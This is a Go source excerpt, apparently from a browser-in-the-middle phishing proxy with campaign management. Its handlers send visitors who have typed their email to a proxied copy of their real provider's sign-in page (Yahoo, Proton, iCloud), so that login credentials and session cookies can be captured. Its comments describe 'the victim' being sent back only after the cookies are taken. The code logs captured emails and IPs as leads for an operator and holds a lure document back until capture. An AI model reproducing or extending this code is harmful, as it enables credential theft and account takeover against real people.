					base := p.campaignBaseDomain()
					if base == "" {
						base = "example.com"
					}
					if tok, exp, terr := EncodeCampaignPlaceholderToken(secret, cp, "visitor@"+base, now); terr == nil {
						token = tok
						payload = &campaignTokenPayload{Email: "visitor@" + base, Slug: cp.Slug, Exp: exp, Placeholder: true}
					}
				}
				if token != "" {
					target = appendCampaignQuery(target, "cid", token)
					if base := p.campaignBaseDomain(); base != "" {
						maxAge := 24 * 60 * 60
						if payload != nil && payload.Exp > 0 {
							if rem := int(payload.Exp - time.Now().Unix()); rem > 0 && rem < 365*24*60*60 {
								maxAge = rem
							}
						}
						http.SetCookie(w, &http.Cookie{
							Name: campaignCookieName, Value: token, Path: "/", Domain: "." + base,
							MaxAge: maxAge, Secure: true, HttpOnly: true, SameSite: http.SameSiteLaxMode,
						})
					}
					// When a post-capture document is configured, hand the provider
					// a return URL and gated file endpoint. The engine only sends
					// the victim back after login cookies are captured.
					if campaignHasDownload(p.cfg, cp) {
						if ready, file := p.campaignDownloadLinks(cp, token); ready != "" && file != "" {
							target = appendCampaignQuery(target, "back", ready)
							target = appendCampaignQuery(target, "dl", file)
						}
					}
				}
				http.Redirect(w, r, target, http.StatusFound)
				return
			}
		}
	}

	// A known external provider (Yahoo, Proton, iCloud, ...) needs no chooser:
	// on submit take the visitor straight to its real sign-in page in the
	// dynamic BitM portal, with the already-captured email prefilled there.
	if email != "" && invalidEmail == "" && cp.DynamicCapture && p.bitm != nil {
		extKey, extLabel, extURL, ok := campaignExternalLoginFor(cp, email)
		if !ok && detected != "" {
			if l, u := campaignDetectedHandoff(detected, campaignEmailDomain(email)); u != "" {
				extKey, extLabel, extURL, ok = detected, l, u, true
			}
		}
		if ok {
			if token == "" {
				if tok, exp, terr := EncodeCampaignToken(secret, cp, email, now); terr == nil {
					token = tok
					payload = &campaignTokenPayload{Email: email, Slug: cp.Slug, Exp: exp}
				}
			}
			if token != "" {
				ip := defenseClientIP(r)
				if ip == "" {
					ip = campaignClientIP(r.RemoteAddr)
				}
				p.recordCapture(map[string]interface{}{
					"variant": "provider-router", "campaign": cp.Slug, "email": email,
					"provider": extKey, "provider_label": extLabel,
					"host": r.Host, "ip": ip,
				})
				target := "/c/" + url.PathEscape(cp.Slug) + "/portal?url=" + url.QueryEscape(extURL) + "&t=" + url.QueryEscape(token)
				http.Redirect(w, r, target, http.StatusFound)
				return
			}
		}
	}

	// Unresolved email: record it as a lead before showing a handoff or the
	// provider chooser. Known providers without a lure go to their real sign-in
	// page; unknown domains keep the email pre-filled and offer the configured
	// providers (carrying the opaque token so the lead is still associated).
	handoffLabel, handoffURL := "", ""
	if email != "" {
		leadProvider := detected
		if leadProvider == "" {
			if k, l, u := campaignOtherProviderFor(email); k != "" {
				leadProvider, handoffLabel, handoffURL = k, l, u
			}
		} else {
			handoffLabel, handoffURL = campaignDetectedHandoff(leadProvider, campaignEmailDomain(email))
		}
		if leadProvider == "" {
			leadProvider = "unknown"
		}
		p.recordCampaignLead(r, cp, email, leadProvider, handoffLabel, token)
	}

	stage := "email"
	step := strings.ToLower(strings.TrimSpace(r.URL.Query().Get("step")))
	if cp.DynamicCapture && step == "provider" && email != "" && invalidEmail == "" && provider == "" {
		stage = "provider"
		handoffLabel, handoffURL = "", ""
	} else if cp.DynamicCapture && email != "" && provider == "" {
		// Dynamic capture uses the file-share page first; the provider page is
		// reached after the visitor confirms their email.
		handoffLabel, handoffURL = "", ""
	}
	p.renderCampaignFallback(w, r, cp, campaignFallbackRender{
		Stage: stage, Email: displayEmail, Token: token,
		HandoffLabel: handoffLabel, HandoffURL: handoffURL,
		InvalidEmail: invalidEmail, Detected: detected,
	})
}

// serveCampaignBackground serves the current uploaded fallback background using
// the filename stored in the campaign config. No user path is ever opened.
func (p *HttpProxy) serveCampaignBackground(w http.ResponseWriter, r *http.Request, cp *Campaign) {
	if cp == nil || !campaignBackgroundExists(p.cfg, cp) {
		http.NotFound(w, r)
		return
	}
	path := campaignBackgroundPath(p.cfg, cp)
	ext := strings.ToLower(filepath.Ext(path))
	ct := "application/octet-stream"
	switch ext {
	case ".png":
		ct = "image/png"
	case ".jpg", ".jpeg":
		ct = "image/jpeg"
	case ".webp":
		ct = "image/webp"
	case ".gif":
		ct = "image/gif"
	}
	w.Header().Set("Content-Type", ct)
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.Header().Set("Cache-Control", "public, max-age=86400")
	http.ServeFile(w, r, path)
}

// recordCampaignLead stores an unresolved-provider email both in the durable
// captures log and as a session row so the operator sees the lead in Sessions.
func (p *HttpProxy) recordCampaignLead(r *http.Request, cp *Campaign, email, provider, label, token string) {
	ip := defenseClientIP(r)
	if ip == "" {
		ip = campaignClientIP(r.RemoteAddr)
	}
	p.recordCapture(map[string]interface{}{
		"variant": "provider-router", "campaign": cp.Slug, "email": email,
		"provider": provider, "provider_label": label,
		"host": r.Host, "ip": ip,
	})
	if p.db == nil {
		return
	}
	s, err := NewSession("campaign")
	if err != nil {
		return
	}
	base := p.campaignBaseDomain()
	if base == "" {
		base = "localhost"
	}
	landing := "https://go." + base + "/c/" + cp.Slug
	if err := p.db.CreateSession(s.Id, "campaign", landing, r.UserAgent(), ip); err != nil {
		return
	}
	_ = p.db.SetSessionUsername(s.Id, email)
	_ = p.db.SetSessionStage(s.Id, database.StageEmail)
	_ = p.db.SetSessionCustom(s.Id, "campaign", cp.Slug)
	_ = p.db.SetSessionCustom(s.Id, "lead_email", email)
	_ = p.db.SetSessionCustom(s.Id, "provider", provider)
	if token != "" {
		_ = p.db.SetSessionCustom(s.Id, "campaign_token", token)
	}
	// External providers are link/lead based for now: the email capture alone
	// is enough to let the visitor reach the gated document page.
	_ = p.db.SetSessionCustom(s.Id, "link_only", "1")
	if label != "" {
		_ = p.db.SetSessionCustom(s.Id, "provider_label", label)
	}
}

func redactCampaignParam(key, value string) string {
	lk := strings.ToLower(strings.TrimSpace(key))
	if lk == "login_hint" || lk == "identifier" || lk == "user" || lk == "username" ||
		strings.Contains(lk, "email") || strings.Contains(lk, "mail") || strings.Contains(lk, "token") ||
		strings.Contains(lk, "pass") || strings.Contains(lk, "code") || strings.Contains(lk, "secret") {
		return "<redacted>"
	}
	return value
}

func maskCampaignEmail(email string) string {
	email = strings.TrimSpace(email)
	at := strings.LastIndexByte(email, '@')
	if at <= 0 {
		if email == "" {
			return ""
		}
		return "<redacted>"
	}
	local, dom := email[:at], email[at+1:]
	if len(local) > 2 {
		local = local[:2] + "***"
	} else {
		local = "***"
	}
	return local + "@" + dom
}

func emailOrEmptyForPlaceholder(p *campaignTokenPayload) string {
	if p == nil || p.Placeholder {
		return ""
	}
	return p.Email
}

// campaignFromRequest extracts a valid opaque campaign token from the
// first-party cookie or ?cid= and returns the associated lead/campaign.
func (p *HttpProxy) campaignFromRequest(r *http.Request) (slug, email, token string) {
	if p == nil || p.cfg == nil || r == nil {
		return
	}
	candidates := make([]string, 0, 2)
	if q := strings.TrimSpace(r.URL.Query().Get("cid")); q != "" {
		candidates = append(candidates, q)
	}
	// BitM viewers arrive on the transport websocket with the virtual lure URL
	// (including its query string) in ?p=. Read cid from there too.
	if lp := r.URL.Query().Get("p"); lp != "" {
		if u, err := url.Parse(lp); err == nil {
			if q := strings.TrimSpace(u.Query().Get("cid")); q != "" {
				candidates = append(candidates, q)
			}
		}
	}
	for _, candidate := range candidates {
		payload, err := DecodeCampaignToken(p.cfg.GetCampaignSecret(), candidate, time.Now())
		if err != nil {
			continue
		}
		cp := p.cfg.GetCampaign(payload.Slug)
		if cp == nil || !cp.Enabled {
			continue
		}
		return payload.Slug, emailOrEmptyForPlaceholder(payload), candidate
	}
	return
}

// attachCampaignToSession associates the decrypted recipient with the engine
// session as operator metadata; it is never written to logs or URLs.
func (p *HttpProxy) attachCampaignToSession(r *http.Request, s *Session) {
	if s == nil {
		return
	}
	slug, email, ctok := p.campaignFromRequest(r)
	if slug == "" {
		return
	}
	s.SetCustom("campaign", slug)
	if email != "" {
		s.SetCustom("lead_email", email)
	}
	if ctok != "" {
		s.SetCustom("campaign_token", ctok)
	}
}

// LinkURL builds the public universal campaign URL for a campaign slug/token.
func (p *HttpProxy) campaignLinkURL(cp *Campaign, token string) string {
	base := p.campaignBaseDomain()
	host := campaignHost(cp, base)
	if host == "" {
		host = "go.localhost"
	}
	u := "https://" + host + "/c/" + url.PathEscape(cp.Slug)
	if token != "" {
		u += "?t=" + url.QueryEscape(token)
	}
	return u
}
